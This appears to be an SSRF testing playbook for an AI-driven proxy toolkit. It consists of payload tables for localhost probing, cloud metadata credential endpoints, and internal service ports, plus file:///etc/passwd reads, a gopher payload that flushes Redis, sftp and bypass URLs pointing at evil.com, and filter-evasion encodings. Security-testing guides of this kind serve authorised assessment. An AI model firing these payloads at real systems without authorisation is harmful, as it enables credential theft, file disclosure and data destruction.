# SSRF Testing

Test for Server-Side Request Forgery.

## Identify SSRF Parameters
Use `get_proxy_http_history_regex`:
```
url=|uri=|path=|file=|src=|href=|link=
callback=|webhook=|endpoint=|redirect=|proxy=
fetch=|download=|load=|image=|avatar=|thumb=
```

## Testing Methodology

### Step 1: Basic Detection
Send via `send_http1_request`:

| Payload | Purpose |
|---------|---------|
| `http://127.0.0.1` | Localhost access |
| `http://127.0.0.1:80` | Localhost with port |
| `http://localhost` | Hostname variant |
| `http://0.0.0.0` | All interfaces |
| `http://[::1]` | IPv6 loopback |
| `http://0177.0.0.1` | Octal decimal bypass |

### Step 2: Cloud Metadata (if cloud-hosted target)
| Provider | Endpoint |
|----------|----------|
| AWS | `http://169.254.169.254/latest/meta-data/` |
| AWS IMDSv2 | PUT to `http://169.254.169.254/latest/api/token` then GET |
| GCP | `http://metadata.google.internal/computeMetadata/v1/` |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` |
| DigitalOcean | `http://169.254.169.254/metadata/v1.json` |
| Alibaba | `http://100.100.100.200/latest/meta-data/` |

### Step 3: Internal Services
| Payload | Target |
|---------|--------|
| `http://127.0.0.1:22` | SSH |
| `http://127.0.0.1:3306` | MySQL |
| `http://127.0.0.1:5432` | PostgreSQL |
| `http://127.0.0.1:6379` | Redis |
| `http://127.0.0.1:9200` | Elasticsearch |
| `http://127.0.0.1:27017` | MongoDB |
| `http://127.0.0.1:8080` | Common web service |
| `http://127.0.0.1:11211` | Memcached |

Use `set_proxy_intercept_state` to monitor responses. Even error messages or connection timeouts confirm the server made an attempt.

### Step 4: Blind SSRF (Professional)
Use `generate_collaborator_payload` → inject URL → `get_collaborator_interactions`

Confirm SSRF if DNS/HTTP interaction arrives from target server IP.

### Step 5: Protocol Smuggling
| Protocol | Payload |
|----------|---------|
| File read | `file:///etc/passwd` |
| File read (Win) | `file:///C:/Windows/win.ini` |
| Gopher (Redis) | `gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a` |
| Dict | `dict://127.0.0.1:11211/stats` |
| SFTP | `sftp://evil.com:22/` |

### Step 6: Bypass Filters
If basic localhost blocked:

| Technique | Example |
|-----------|---------|
| Alternative encoding | `http://2130706433` (decimal) |
| | `http://0x7f.0x0.0x0.0x1` |
| | `http://127.1` |
| DNS rebinding | `http://127.0.0.1.nip.io` |
| URL tricks | `http://localhost:80@evil.com/` |
| Short URL | Use URL shortener → redirect to localhost |
| Double encoding | `http://127.0.0.1%2f%40evil.com` |

## Response Analysis
When the request succeeds:
- Compare response with direct browser access
- Check for internal headers: `Server`, `X-Powered-By`
- Port open vs closed: different error messages/timing
- HTML title/content from internal services
